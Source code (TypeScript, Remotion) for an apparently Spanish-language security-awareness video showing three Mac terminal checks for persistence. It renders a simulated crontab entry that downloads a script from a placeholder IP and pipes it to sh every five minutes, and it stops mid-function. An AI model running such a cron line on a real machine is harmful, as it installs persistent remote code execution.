// Reel "3 comandos para saber si alguien está dentro de tu Mac" (2026-12-24). Voz IA (Emilio, eleven_v4, tranquila).
// Estilo Gotham hacker (ciberseguridad): ciudad nocturna con lluvia detrás y una terminal de macOS recreada
// (marcada "EJEMPLO") donde se teclean los tres comandos. Subtítulos arriba con caja de selección.
// Todo se ancla a timing.json (tiempos reales de la voz).
import React, { useLayoutEffect, useRef, useState } from "react";
import { AbsoluteFill, Audio, continueRender, delayRender, staticFile, useCurrentFrame, useVideoConfig } from "remotion";
import "@fontsource/inter/600.css";
import "@fontsource/inter/800.css";
import "@fontsource/inter/900.css";
import "@fontsource/jetbrains-mono/500.css";
import "@fontsource/jetbrains-mono/700.css";
import "@fontsource/jetbrains-mono/800.css";
import TIMING from "./timing.json";

type Ctx = CanvasRenderingContext2D;
type Word = { w: string; line: number; start: number; end: number };
const W = 1080;
const H = 1920;
const words = (TIMING as { duration: number; words: Word[] }).words;
const LAST = words[words.length - 1].end;
export const END = LAST + 1.1;

const norm = (s: string) =>
  s
    .toLowerCase()
    .normalize("NFD")
    .replace(/[\u0300-\u036f]/g, "")
    .replace(/[^a-z0-9.]/g, "")
    .replace(/\.$/, "");
// inicio de la n-ésima vez (desde 1) que se dice la palabra
export const A = (q: string, n = 1): number => {
  const hits = words.filter((w) => norm(w.w) === norm(q));
  if (!hits[n - 1]) throw new Error(`palabra no encontrada: ${q} #${n}`);
  return hits[n - 1].start;
};

// ---------- utilidades ----------
const clamp = (x: number, a = 0, b = 1) => Math.min(b, Math.max(a, x));
const lerp = (a: number, b: number, t: number) => a + (b - a) * t;
const easeOut = (t: number) => 1 - Math.pow(1 - clamp(t), 3);
const easeInOut = (t: number) => {
  const x = clamp(t);
  return x < 0.5 ? 4 * x * x * x : 1 - Math.pow(-2 * x + 2, 3) / 2;
};
const pop = (t: number, t0: number, d = 0.35) => {
  const p = clamp((t - t0) / d);
  if (p <= 0) return 0;
  return 1 + Math.sin(p * Math.PI) * 0.12 * (1 - p) - Math.pow(1 - p, 3);
};
const fadeIn = (t: number, t0: number, d = 0.25) => clamp((t - t0) / d);
const fadeOut = (t: number, t1: number, d = 0.25) => 1 - clamp((t - t1) / d);
const rng = (seed: number) => {
  let s = seed >>> 0;
  return () => {
    s = (s * 1664525 + 1013904223) >>> 0;
    return s / 4294967296;
  };
};
const rr = (ctx: Ctx, x: number, y: number, w: number, h: number, r: number) => {
  ctx.beginPath();
  ctx.moveTo(x + r, y);
  ctx.arcTo(x + w, y, x + w, y + h, r);
  ctx.arcTo(x + w, y + h, x, y + h, r);
  ctx.arcTo(x, y + h, x, y, r);
  ctx.arcTo(x, y, x + w, y, r);
  ctx.closePath();
};

const MONO = "JetBrains Mono";
const SANS = "Inter";
const RED = "#ff4d5e";
const GRN = "#4ade80";
const YEL = "#ffd23f";
const CYAN = "#6fd3ff";
const ACC = "#ffd23f"; // acento del vídeo: amarillo Gotham

// ---------- momentos clave (de la voz) ----------
const T = {
  virus: A("virus"),
  abre: A("abre"),
  tres: A("tres"),
  primero: A("primero"),
  crontab: A("crontab"),
  normal: A("lo"),
  si: A("si"),
  curl: A("curl"),
  descarga: A("descarga"),
  segundo: A("segundo"),
  perfiles: A("perfiles"),
  casa: A("casa") - 0.5,
  ninguno: A("ninguno"),
  pero: A("pero"),
  arranca: A("arranca"),
  launch: A("launchagents"),
  escondite: A("escondite"),
  malware: A("malware"),
  este: A("este"),
  actualizador: A("actualizador"),
  otro: A("otro"),
  finder: A("finder"),
  ves: A("ves"),
  aunque: A("aunque"),
  no: A("no", 1),
  pegaselo: A("pegaselo"),
  claude: A("claude"),
  explique: A("explique"),
  si2: A("si", 2),
  mandaselo: A("mandaselo"),
  sigueme: A("sigueme"),
};

// ---------- fondo: Gotham de noche ----------
type Bld = { x: number; w: number; h: number; win: { x: number; y: number; on: number }[]; spire: number };
const makeCity = (seed: number, n: number, minH: number, maxH: number, wmin: number, wmax: number): Bld[] => {
  const r = rng(seed);
  const out: Bld[] = [];
  let x = -120;
  for (let i = 0; i < n && x < W + 200; i++) {
    const w = lerp(wmin, wmax, r());
    const h = lerp(minH, maxH, r() * r() * 0.6 + r() * 0.4);
    const win: Bld["win"] = [];
    for (let yy = 30; yy < h - 20; yy += 34)
      for (let xx = 16; xx < w - 16; xx += 26) if (r() < 0.32) win.push({ x: xx, y: yy, on: r() });
    out.push({ x, w, h, win, spire: r() < 0.25 ? lerp(30, 120, r()) : 0 });
    x += w + lerp(-10, 20, r());
  }
  return out;
};
const FAR = makeCity(7, 40, 300, 760, 70, 150);
const NEAR = makeCity(21, 30, 380, 1000, 110, 220);
const DROPS = (() => {
  const r = rng(99);
  return Array.from({ length: 140 }, () => ({ x: r() * W, y: r() * H, l: lerp(30, 70, r()), v: lerp(1500, 2300, r()) }));
})();

const drawCity = (ctx: Ctx, t: number, zoom: number, alarm: number) => {
  // cielo
  const g = ctx.createLinearGradient(0, 0, 0, H);
  g.addColorStop(0, "#05060f");
  g.addColorStop(0.55, "#121a3a");
  g.addColorStop(1, "#2a1f3d");
  ctx.fillStyle = g;
  ctx.fillRect(0, 0, W, H);
  ctx.save();
  ctx.translate(W / 2, H * 0.75);
  ctx.scale(zoom, zoom);
  ctx.translate(-W / 2, -H * 0.75);
  // luna con halo
  const mx = 830 - t * 2, my = 1230;
  const halo = ctx.createRadialGradient(mx, my, 40, mx, my, 360);
  halo.addColorStop(0, "rgba(255,240,200,0.35)");
  halo.addColorStop(1, "rgba(255,240,200,0)");
  ctx.fillStyle = halo;
  ctx.fillRect(mx - 360, my - 360, 720, 720);
  ctx.fillStyle = "#f3ead2";
  ctx.beginPath();
  ctx.arc(mx, my, 120, 0, Math.PI * 2);
  ctx.fill();
  // haces de luz
  ctx.save();
  ctx.globalCompositeOperation = "lighter";
  for (const [bx, ph] of [
    [220, 0],
    [900, 2],
  ] as const) {
    const ang = -Math.PI / 2 + Math.sin(t * 0.35 + ph) * 0.35;
    ctx.save();
    ctx.translate(bx, H * 0.82);
    ctx.rotate(ang + Math.PI / 2);
    const bg = ctx.createLinearGradient(0, 0, 0, -1500);
    bg.addColorStop(0, "rgba(255,230,160,0.16)");
    bg.addColorStop(1, "rgba(255,230,160,0)");
    ctx.fillStyle = bg;
    ctx.beginPath();
    ctx.moveTo(-14, 0);
    ctx.lineTo(-150, -1500);
    ctx.lineTo(150, -1500);
    ctx.lineTo(14, 0);
    ctx.fill();
    ctx.restore();
  }
  ctx.restore();
  // edificios
  const base = H * 0.95;
  const layer = (bs: Bld[], col: string, winCol: string, par: number) => {
    const off = -t * par;
    for (const b of bs) {
      const x = b.x + off;
      ctx.fillStyle = col;
      ctx.fillRect(x, base - b.h, b.w, b.h + 200);
      if (b.spire) {
        ctx.beginPath();
        ctx.moveTo(x + b.w * 0.35, base - b.h);
        ctx.lineTo(x + b.w * 0.5, base - b.h - b.spire);
        ctx.lineTo(x + b.w * 0.65, base - b.h);
        ctx.fill();
      }
      for (const wv of b.win) {
        const flick = wv.on > 0.92 ? 0.5 + 0.5 * Math.sin(t * 6 + wv.on * 40) : 1;
        ctx.fillStyle = winCol;
        ctx.globalAlpha = (0.35 + wv.on * 0.6) * flick;
        ctx.fillRect(x + wv.x, base - b.h + wv.y, 12, 18);
      }
      ctx.globalAlpha = 1;
    }
  };
  layer(FAR, "#151a33", "#ffd98a", 4);
  layer(NEAR, "#0a0c18", alarm > 0 ? `rgb(255,${Math.round(lerp(210, 90, alarm))},${Math.round(lerp(120, 90, alarm))})` : "#ffcf70", 9);
  ctx.restore();
  // niebla baja
  const fog = ctx.createLinearGradient(0, H * 0.7, 0, H);
  fog.addColorStop(0, "rgba(60,50,90,0)");
  fog.addColorStop(1, "rgba(60,50,90,0.45)");
  ctx.fillStyle = fog;
  ctx.fillRect(0, H * 0.7, W, H * 0.3);
  // lluvia
  ctx.strokeStyle = "rgba(190,205,255,0.22)";
  ctx.lineWidth = 2;
  ctx.beginPath();
  for (const d of DROPS) {
    const y = (d.y + t * d.v) % (H + 100) - 50;
    const x = (d.x - t * d.v * 0.18 + W * 4) % W;
    ctx.moveTo(x, y);
    ctx.lineTo(x - d.l * 0.18, y + d.l);
  }
  ctx.stroke();
  // tinte rojo de alarma
  if (alarm > 0) {
    ctx.fillStyle = `rgba(255,40,60,${0.12 * alarm})`;
    ctx.fillRect(0, 0, W, H);
  }
};

// ---------- texto ----------
const txt = (
  ctx: Ctx,
  s: string,
  x: number,
  y: number,
  o: { size?: number; weight?: number; font?: string; color?: string; align?: CanvasTextAlign; a?: number; shadow?: boolean } = {}
) => {
  const { size = 40, weight = 800, font = SANS, color = "#fff", align = "center", a = 1, shadow = true } = o;
  if (a <= 0) return;
  ctx.save();
  ctx.globalAlpha *= a;
  ctx.font = `${weight} ${size}px ${font}`;
  ctx.textAlign = align;
  ctx.textBaseline = "middle";
  if (shadow) {
    ctx.shadowColor = "rgba(0,0,0,0.8)";
    ctx.shadowBlur = 18;
  }
  ctx.fillStyle = color;
  ctx.fillText(s, x, y);
  ctx.restore();
};
const tw = (ctx: Ctx, s: string, size: number, weight = 800, font = SANS) => {
  ctx.font = `${weight} ${size}px ${font}`;
  return ctx.measureText(s).width;
};

// caja de selección tipo Figma
const figmaBox = (ctx: Ctx, x: number, y: number, w: number, h: number, a: number, col = "#2f8cff") => {
  if (a <= 0) return;
  ctx.save();
  ctx.globalAlpha *= a;
  ctx.strokeStyle = col;
  ctx.lineWidth = 3;
  ctx.strokeRect(x, y, w, h);
  ctx.fillStyle = "#fff";
  for (const [hx, hy] of [
    [x, y],
    [x + w, y],
    [x, y + h],
    [x + w, y + h],
  ]) {
    ctx.fillRect(hx - 7, hy - 7, 14, 14);
    ctx.strokeRect(hx - 7, hy - 7, 14, 14);
  }
  ctx.restore();
};

// chip / etiqueta con punto y línea
const chip = (ctx: Ctx, s: string, x: number, y: number, sc: number, bg: string, fg = "#fff", size = 30) => {
  if (sc <= 0) return;
  ctx.save();
  ctx.translate(x, y);
  ctx.scale(sc, sc);
  const w = tw(ctx, s, size, 800, MONO) + 40;
  const h = size * 1.7;
  ctx.shadowColor = "rgba(0,0,0,0.6)";
  ctx.shadowBlur = 20;
  ctx.fillStyle = bg;
  rr(ctx, -w / 2, -h / 2, w, h, 12);
  ctx.fill();
  ctx.shadowBlur = 0;
  ctx.font = `800 ${size}px ${MONO}`;
  ctx.textAlign = "center";
  ctx.textBaseline = "middle";
  ctx.fillStyle = fg;
  ctx.fillText(s, 0, 2);
  ctx.restore();
};

const stamp = (ctx: Ctx, s: string, x: number, y: number, t: number, t0: number, col = RED, rot = -0.08, size = 64) => {
  const p = clamp((t - t0) / 0.2);
  if (p <= 0) return;
  const sc = lerp(2, 1, easeOut(p));
  ctx.save();
  ctx.translate(x, y);
  ctx.rotate(rot);
  ctx.scale(sc, sc);
  ctx.globalAlpha *= clamp(p * 1.6);
  ctx.font = `900 ${size}px ${SANS}`;
  ctx.textAlign = "center";
  ctx.textBaseline = "middle";
  const w = ctx.measureText(s).width + 56;
  ctx.fillStyle = "rgba(8,8,16,0.82)";
  rr(ctx, -w / 2, -size * 0.75, w, size * 1.5, 10);
  ctx.fill();
  ctx.strokeStyle = col;
  ctx.lineWidth = 8;
  ctx.stroke();
  ctx.fillStyle = col;
  ctx.fillText(s, 0, 4);
  ctx.restore();
};

// ---------- subtítulos (arriba) ----------
const KEYS = new Set(["virus", "terminal", "tres", "crontab", "vacio", "curl", "minutos", "perfiles", "ninguno", "launchagents", "malware", "google", "finder", "raro", "borres", "claude", "mandaselo", "noticiasde.ia"]);
const chunks: Word[][] = (() => {
  const out: Word[][] = [];
  let cur: Word[] = [];
  let len = 0;
  for (const w of words) {
    const l = w.w.length;
    if (cur.length && (len + l > 22 || cur[0].line !== w.line)) {
      out.push(cur);
      cur = [];
      len = 0;
    }
    cur.push(w);
    len += l + 1;
  }
  if (cur.length) out.push(cur);
  return out;
})();
const captions = (ctx: Ctx, t: number) => {
  const i = chunks.findIndex((c, k) => t >= c[0].start - 0.08 && t < (chunks[k + 1]?.[0].start ?? c[c.length - 1].end + 0.8) - 0.08);
  if (i < 0) return;
  const c = chunks[i];
  const size = 58;
  const gap = 18;
  const ws = c.map((w) => w.w.replace(/[,:]/g, ""));
  const widths = ws.map((w) => tw(ctx, w, size, 800));
  const total = widths.reduce((a, b) => a + b, 0) + gap * (ws.length - 1);
  const sc = Math.min(1, 980 / total);
  const y = 330;
  const p = pop(t, c[0].start - 0.08, 0.22);
  ctx.save();
  ctx.translate(W / 2, y);
  ctx.scale(sc * (0.92 + 0.08 * p), sc * (0.92 + 0.08 * p));
  let x = -total / 2;
  ws.forEach((w, k) => {
    const said = t >= c[k].start;
    const isKey = KEYS.has(norm(w));
    const col = said ? (isKey ? ACC : "#ffffff") : "rgba(255,255,255,0.38)";
    txt(ctx, w, x + widths[k] / 2, 0, { size, weight: 800, color: col });
    if (isKey && said) figmaBox(ctx, x - 10, -size * 0.66, widths[k] + 20, size * 1.32, fadeIn(t, c[k].start, 0.12));
    x += widths[k] + gap;
  });
  ctx.restore();
};

// ---------- terminal de macOS (recreada) ----------
type Line = { s: string; t0: number; kind: "cmd" | "out" | "cont"; col?: string; bold?: boolean; type?: number };
const FS = 31; // tamaño de letra
const LH = 47; // alto de línea
const TX = 70; // x de la ventana
const TWID = 940; // ancho de la ventana (siempre entera)

const termLines = (t: number): { lines: Line[]; title: string } => {
  // Grupo 1: crontab
  if (t < T.segundo - 0.1) {
    const L: Line[] = [{ s: "crontab -l", t0: T.primero, kind: "cmd" }];
    if (t < T.si) L.push({ s: "crontab: no crontab for tu", t0: T.normal - 0.15, kind: "out", col: "#c9d1d9" });
    else
      L.push(
        { s: "*/5 * * * * curl -s \\", t0: T.si, kind: "out", col: RED, bold: true },
        { s: "  203.0.113.88/x.sh | sh", t0: T.si + 0.15, kind: "out", col: RED, bold: true }
      );
    return { lines: L, title: "tu — zsh" };
  }
  // Grupo 2: perfiles
  if (t < T.pero - 0.1) {
    const L: Line[] = [
      { s: "sudo profiles list", t0: T.segundo, kind: "cmd" },
      { s: "Password: ••••••••", t0: T.perfiles + 0.2, kind: "out", col: "#8b949e" },
      { s: "There are no configuration", t0: T.casa, kind: "out", col: GRN },
      { s: "profiles installed", t0: T.casa + 0.05, kind: "out", col: GRN },
    ];
    return { lines: L, title: "tu — sudo — zsh" };
  }
  // Grupo 3: LaunchAgents y LaunchDaemons
  const L: Line[] = [
    { s: "ls ~/Library/LaunchAgents \\", t0: T.pero, kind: "cmd" },
    { s: "   /Library/LaunchAgents \\", t0: T.pero + 0.75, kind: "cont" },
    { s: "   /Library/LaunchDaemons", t0: T.pero + 1.35, kind: "cont" },
  ];
  const o = T.launch - 0.1;
  const rows: [string, string?][] = [
    ["/Users/tu/Library/LaunchAgents:", "#8b949e"],
    ["com.google.keystone.agent.plist"],
    ["com.spotify.client.startuphelper.plist"],
    [""],
    ["/Library/LaunchAgents:", "#8b949e"],
    ["us.zoom.updater.login.check.plist"],
    [""],
    ["/Library/LaunchDaemons:", "#8b949e"],
    ["com.finder.helper.plist"],
    ["us.zoom.ZoomDaemon.plist"],
  ];
  rows.forEach(([s, col], k) => L.push({ s, t0: o + k * 0.07, kind: "out", col: col ?? "#e6edf3" }));
  return { lines: L, title: "tu — zsh — 80×24" };
};
// fila (índice dentro de las líneas de salida del grupo 3) → para resaltar
const ROW_KEYSTONE = 4; // 3 líneas de comando + 1 cabecera
const ROW_FINDER = 11;

const terminal = (ctx: Ctx, t: number, x: number, y: number, sc: number, a: number, hi: { row: number; col: string; a: number }[]) => {
  if (a <= 0 || sc <= 0) return { rowY: (_: number) => 0 };
  const { lines, title } = termLines(t);
  const vis = lines.filter((l) => t >= l.t0);
  const nLines = Math.max(vis.length, 4);
  const hh = 58;
  const bodyH = 40 + nLines * LH + 30;
  ctx.save();
  ctx.globalAlpha *= a;
  ctx.translate(x + TWID / 2, y);
  ctx.scale(sc, sc);
  ctx.translate(-TWID / 2, 0);
  // sombra + ventana
  ctx.shadowColor = "rgba(0,0,0,0.7)";
  ctx.shadowBlur = 60;
  ctx.shadowOffsetY = 20;
  ctx.fillStyle = "rgba(13,17,23,0.96)";
  rr(ctx, 0, 0, TWID, hh + bodyH, 20);
  ctx.fill();
  ctx.shadowColor = "transparent";
  // barra de título
  ctx.save();
  rr(ctx, 0, 0, TWID, hh + bodyH, 20);
  ctx.clip();
  const hg = ctx.createLinearGradient(0, 0, 0, hh);
  hg.addColorStop(0, "#3a3d44");
  hg.addColorStop(1, "#2c2f35");
  ctx.fillStyle = hg;
  ctx.fillRect(0, 0, TWID, hh);
  ctx.fillStyle = "#1c1f24";
  ctx.fillRect(0, hh - 1, TWID, 1);
  ctx.restore();
  ctx.strokeStyle = "rgba(255,255,255,0.12)";
  ctx.lineWidth = 2;
  rr(ctx, 0, 0, TWID, hh + bodyH, 20);
  ctx.stroke();
  ["#ff5f57", "#febc2e", "#28c840"].forEach((c, k) => {
    ctx.fillStyle = c;
    ctx.beginPath();
    ctx.arc(32 + k * 34, hh / 2, 11, 0, Math.PI * 2);
    ctx.fill();
  });
  txt(ctx, title, TWID / 2, hh / 2 + 1, { size: 24, weight: 600, font: SANS, color: "#c4c7cc", shadow: false });
  // marca de ejemplo
  ctx.font = `800 19px ${MONO}`;
  const ew = ctx.measureText("EJEMPLO").width + 22;
  ctx.fillStyle = "rgba(255,210,63,0.16)";
  rr(ctx, TWID - ew - 18, hh / 2 - 15, ew, 30, 8);
  ctx.fill();
  txt(ctx, "EJEMPLO", TWID - 18 - ew / 2, hh / 2 + 1, { size: 19, weight: 800, font: MONO, color: YEL, shadow: false });
  // resaltados
  const rowY = (k: number) => hh + 40 + k * LH;
  for (const h of hi) {
    if (h.a <= 0 || h.row >= vis.length) continue;
    ctx.save();
    ctx.globalAlpha *= h.a;
    ctx.fillStyle = h.col === RED ? "rgba(255,77,94,0.2)" : "rgba(74,222,128,0.16)";
    ctx.fillRect(14, rowY(h.row) - LH / 2 + 2, TWID - 28, LH - 4);
    ctx.strokeStyle = h.col;
    ctx.lineWidth = 3;
    ctx.strokeRect(14, rowY(h.row) - LH / 2 + 2, TWID - 28, LH - 4);
    ctx.restore();
  }
  // líneas
  vis.forEach((l, k) => {
    const yy = rowY(k);
    let xx = 34;
    let s = l.s;
    if (l.kind === "cmd" || l.kind === "cont") {
      const n = Math.floor((t - l.t0) * 34);
      s = l.s.slice(0, Math.max(0, n));
      if (l.kind === "cmd") {
        txt(ctx, "tu@MacBook ~ %", xx, yy, { size: FS, weight: 700, font: MONO, color: CYAN, align: "left", shadow: false });
        xx += tw(ctx, "tu@MacBook ~ % ", FS, 700, MONO);
      }
      txt(ctx, s, xx, yy, { size: FS, weight: 700, font: MONO, color: "#ffffff", align: "left", shadow: false });
      // cursor
      const typing = n < l.s.length;
      const isLast = k === vis.length - 1;
      if ((typing || isLast) && Math.floor(t * 2.4) % 2 === 0) {
        ctx.fillStyle = "#e6edf3";
        ctx.fillRect(xx + tw(ctx, s, FS, 700, MONO) + 4, yy - FS * 0.55, FS * 0.55, FS * 1.1);
      }
    } else {
      txt(ctx, s, xx, yy, { size: FS, weight: l.bold ? 800 : 500, font: MONO, color: l.col ?? "#e6edf3", align: "left", shadow: false });
    }
  });
  ctx.restore();
  return { rowY: (k: number) => y + rowY(k) * sc };
};

// ---------- piezas sueltas ----------
const plistIcon = (ctx: Ctx, x: number, y: number, s: number, red: number) => {
  ctx.save();
  ctx.translate(x, y);
  ctx.scale(s, s);
  ctx.fillStyle = "#f4f4f6";
  ctx.beginPath();
  ctx.moveTo(-60, -80);
  ctx.lineTo(30, -80);
  ctx.lineTo(60, -50);
  ctx.lineTo(60, 80);
  ctx.lineTo(-60, 80);
  ctx.closePath();
  ctx.fill();
  ctx.fillStyle = "#cfd2d8";
  ctx.beginPath();
  ctx.moveTo(30, -80);
  ctx.lineTo(30, -50);
  ctx.lineTo(60, -50);
  ctx.closePath();
  ctx.fill();
  ctx.fillStyle = red > 0 ? `rgb(${Math.round(lerp(90, 230, red))},${Math.round(lerp(100, 50, red))},${Math.round(lerp(120, 60, red))})` : "#5a6478";
  rr(ctx, -46, 10, 92, 40, 8);
  ctx.fill();
  ctx.font = `800 24px ${MONO}`;
  ctx.textAlign = "center";
  ctx.textBaseline = "middle";
  ctx.fillStyle = "#fff";
  ctx.fillText("PLIST", 0, 31);
  ctx.fillStyle = "#9aa1ad";
  for (let k = 0; k < 3; k++) ctx.fillRect(-42, -56 + k * 18, 70 - k * 14, 7);
  ctx.restore();
};

const termIcon = (ctx: Ctx, x: number, y: number, s: number) => {
  if (s <= 0) return;
  ctx.save();
  ctx.translate(x, y);
  ctx.scale(s, s);
  ctx.shadowColor = "rgba(0,0,0,0.6)";
  ctx.shadowBlur = 30;
  const g = ctx.createLinearGradient(0, -90, 0, 90);
  g.addColorStop(0, "#4a4d55");
  g.addColorStop(1, "#1d1f24");
  ctx.fillStyle = g;
  rr(ctx, -90, -90, 180, 180, 40);
  ctx.fill();
  ctx.shadowBlur = 0;
  ctx.fillStyle = "#0d1117";
  rr(ctx, -74, -62, 148, 128, 14);
  ctx.fill();
  txt(ctx, ">_", -30, -10, { size: 60, weight: 800, font: MONO, color: "#e6edf3", align: "left", shadow: false });
  ctx.restore();
};

const claudeMark = (ctx: Ctx, x: number, y: number, r: number, rot: number) => {
  ctx.save();
  ctx.translate(x, y);
  ctx.rotate(rot);
  ctx.strokeStyle = "#d97757";
  ctx.lineCap = "round";
  ctx.lineWidth = r * 0.28;
  for (let k = 0; k < 8; k++) {
    const an = (k / 8) * Math.PI * 2;
    ctx.beginPath();
    ctx.moveTo(Math.cos(an) * r * 0.15, Math.sin(an) * r * 0.15);
    ctx.lineTo(Math.cos(an) * r, Math.sin(an) * r);
    ctx.stroke();
  }
  ctx.restore();
};

const wrapLines = (ctx: Ctx, s: string, max: number, size: number, weight: number) => {
  const ws = s.split(" ");
  const out: string[] = [];
  let cur = "";
  for (const w of ws) {
    const tst = cur ? cur + " " + w : w;
    if (tw(ctx, tst, size, weight) > max && cur) {
      out.push(cur);
      cur = w;
    } else cur = tst;
  }
  if (cur) out.push(cur);
  return out;
};

const chatCard = (ctx: Ctx, t: number, x: number, y: number, s: number) => {
  if (s <= 0) return;
  const cw = 900;
  ctx.save();
  ctx.translate(x, y);
  ctx.scale(s, s);
  ctx.translate(-cw / 2, 0);
  ctx.shadowColor = "rgba(0,0,0,0.6)";
  ctx.shadowBlur = 50;
  ctx.fillStyle = "#faf9f5";
  rr(ctx, 0, 0, cw, 560, 32);
  ctx.fill();
  ctx.shadowBlur = 0;
  claudeMark(ctx, 62, 62, 24, t * 0.6);
  txt(ctx, "Claude", 102, 63, { size: 36, weight: 800, color: "#1f1e1d", align: "left", shadow: false });
  txt(ctx, "ILUSTRACIÓN", cw - 40, 63, { size: 20, weight: 800, font: MONO, color: "#a19f98", align: "right", shadow: false });
  ctx.fillStyle = "#e8e6dc";
  ctx.fillRect(0, 118, cw, 2);
  // mensaje del usuario (pegado)
  const u = pop(t, T.pegaselo);
  if (u > 0) {
    ctx.save();
    ctx.globalAlpha *= clamp(u);
    ctx.fillStyle = "#eae7dd";
    rr(ctx, 150, 160, cw - 190, 200, 22);
    ctx.fill();
    txt(ctx, "Me sale esto, ¿es normal?", 186, 210, { size: 32, weight: 600, color: "#1f1e1d", align: "left", shadow: false });
    ctx.fillStyle = "#1f2430";
    rr(ctx, 186, 248, cw - 262, 80, 12);
    ctx.fill();
    txt(ctx, "com.finder.helper.plist", 210, 289, { size: 30, weight: 700, font: MONO, color: "#ff8a95", align: "left", shadow: false });
    ctx.restore();
  }
  // respuesta escribiéndose
  const t0 = T.claude;
  if (t > t0) {
    const full = "Imita a Finder, pero no es de Apple. Mira qué abre antes de borrar nada.";
    const n = Math.floor((t - t0) * 80);
    const shown = full.slice(0, n);
    const ls = wrapLines(ctx, shown, cw - 120, 34, 600);
    claudeMark(ctx, 62, 420, 18, t * 0.6);
    ls.forEach((l, k) => txt(ctx, l, 100, 420 + k * 50, { size: 34, weight: 600, color: "#1f1e1d", align: "left", shadow: false }));
  }
  ctx.restore();
};

const paperPlane = (ctx: Ctx, x: number, y: number, s: number, rot: number) => {
  ctx.save();
  ctx.translate(x, y);
  ctx.rotate(rot);
  ctx.scale(s, s);
  ctx.fillStyle = "#ffffff";
  ctx.beginPath();
  ctx.moveTo(-60, -10);
  ctx.lineTo(70, -50);
  ctx.lineTo(10, 60);
  ctx.lineTo(-5, 15);
  ctx.closePath();
  ctx.fill();
  ctx.fillStyle = "#c9d3e6";
  ctx.beginPath();
  ctx.moveTo(-5, 15);
  ctx.lineTo(70, -50);
  ctx.lineTo(5, 40);
  ctx.closePath();
  ctx.fill();
  ctx.restore();
};

const laptop = (ctx: Ctx, x: number, y: number, s: number, glow: number) => {
  ctx.save();
  ctx.translate(x, y);
  ctx.scale(s, s);
  ctx.fillStyle = "#c9ccd3";
  rr(ctx, -170, -230, 340, 220, 16);
  ctx.fill();
  ctx.fillStyle = "#0d1117";
  rr(ctx, -156, -216, 312, 192, 8);
  ctx.fill();
  if (glow > 0) {
    ctx.fillStyle = `rgba(74,222,128,${0.8 * glow})`;
    ctx.font = `800 70px ${SANS}`;
    ctx.textAlign = "center";
    ctx.textBaseline = "middle";
    ctx.fillText("✓", 0, -120);
  }
  ctx.fillStyle = "#aeb2ba";
  ctx.beginPath();
  ctx.moveTo(-210, -10);
  ctx.lineTo(210, -10);
  ctx.lineTo(190, 14);
  ctx.lineTo(-190, 14);
  ctx.closePath();
  ctx.fill();
  ctx.restore();
};

// ---------- escena por tiempo ----------
const draw = (ctx: Ctx, t: number, frame: number) => {
  // fondo: la ciudad se acerca despacio; alarma roja en los momentos sospechosos
  const alarm =
    Math.max(
      clamp((t - T.virus) / 0.2) * fadeOut(t, T.abre - 0.2, 0.3),
      clamp((t - T.curl) / 0.2) * fadeOut(t, T.segundo - 0.2, 0.3),
      clamp((t - T.este) / 0.2) * fadeOut(t, T.ves, 0.3)
    ) || 0;
  const zoom = 1 + t * 0.004 + (t > T.sigueme ? easeInOut((t - T.sigueme) / 2.5) * 0.12 : 0);
  drawCity(ctx, t, zoom, alarm);

  // velo oscuro para que el primer plano se lea
  ctx.fillStyle = "rgba(4,5,12,0.35)";
  ctx.fillRect(0, 0, W, H);

  // ===== 1) gancho: el archivo "de Google" =====
  if (t < T.abre + 0.4) {
    const out = fadeOut(t, T.abre - 0.05, 0.3);
    const red = clamp((t - T.virus) / 0.25);
    const glitch = t > T.virus && t < T.virus + 0.35 ? Math.sin(frame * 2.7) * 14 : 0;
    const sc = (1 + t * 0.03) * out;
    ctx.save();
    ctx.globalAlpha = out;
    ctx.translate(W / 2 + glitch, 900);
    ctx.scale(sc, sc);
    // tarjeta tipo Finder
    ctx.shadowColor = "rgba(0,0,0,0.6)";
    ctx.shadowBlur = 50;
    ctx.fillStyle = "rgba(30,32,40,0.95)";
    rr(ctx, -470, -260, 940, 520, 28);
    ctx.fill();
    ctx.shadowBlur = 0;
    ctx.strokeStyle = red > 0 ? `rgba(255,77,94,${red})` : "rgba(255,255,255,0.12)";
    ctx.lineWidth = 5;
    rr(ctx, -470, -260, 940, 520, 28);
    ctx.stroke();
    txt(ctx, "~/Library/LaunchAgents", 0, -200, { size: 30, weight: 700, font: MONO, color: "#8b949e", shadow: false });
    plistIcon(ctx, 0, -40, 1.05, red);
    txt(ctx, "com.google.keystone", 0, 115, { size: 46, weight: 800, font: MONO, color: red > 0.5 ? RED : "#ffffff", shadow: false });
    txt(ctx, ".agent.plist", 0, 172, { size: 46, weight: 800, font: MONO, color: red > 0.5 ? RED : "#ffffff", shadow: false });
    ctx.restore();
    chip(ctx, "¿DE GOOGLE?", W / 2 - 230, 1260, pop(t, A("google")) * out, "#ffffff", "#111", 34);
    stamp(ctx, "¿O UN VIRUS?", W / 2 + 170, 1270, t, T.virus, RED, -0.06, 60);
  }

  // ===== 2) abre Terminal: tres comandos =====
  if (t >= T.abre - 0.1 && t < T.primero + 0.3) {
    const out = fadeOut(t, T.primero - 0.1, 0.3);
    termIcon(ctx, W / 2, 720, pop(t, T.abre - 0.1) * out);
    txt(ctx, "Terminal", W / 2, 860, { size: 44, weight: 800, a: fadeIn(t, T.abre + 0.2) * out });
    const cmds = ["crontab -l", "sudo profiles list", "ls ~/Library/Launch…"];
    cmds.forEach((c, k) => {
      const s = pop(t, T.tres + k * 0.22) * out;
      if (s <= 0) return;
      const y = 1010 + k * 135;
      ctx.save();
      ctx.translate(W / 2, y);
      ctx.scale(s, s);
      ctx.fillStyle = "rgba(13,17,23,0.94)";
      rr(ctx, -400, -52, 800, 104, 18);
      ctx.fill();
      ctx.strokeStyle = "rgba(255,210,63,0.6)";
      ctx.lineWidth = 3;
      ctx.stroke();
      ctx.fillStyle = ACC;
      ctx.beginPath();
      ctx.arc(-340, 0, 32, 0, Math.PI * 2);
      ctx.fill();
      txt(ctx, String(k + 1), -340, 2, { size: 40, weight: 900, color: "#111", shadow: false });
      txt(ctx, c, -280, 2, { size: 36, weight: 700, font: MONO, color: "#e6edf3", align: "left", shadow: false });
      ctx.restore();
    });
  }

  // ===== 3) terminal con los tres comandos =====
  if (t >= T.primero - 0.2 && t < T.no + 0.3) {
    const inA = easeOut((t - (T.primero - 0.2)) / 0.4);
    const out = fadeOut(t, T.no - 0.15, 0.3);
    const g = t < T.segundo ? 1 : t < T.pero ? 2 : 3;
    const gStart = g === 1 ? T.primero : g === 2 ? T.segundo : T.pero;
    // empuje de cámara suave en cada grupo (la ventana siempre entera: escala ≤ 1.1)
    const push = 1 + easeInOut((t - gStart) / 4) * 0.04;
    const y = g === 3 ? 560 : 760;
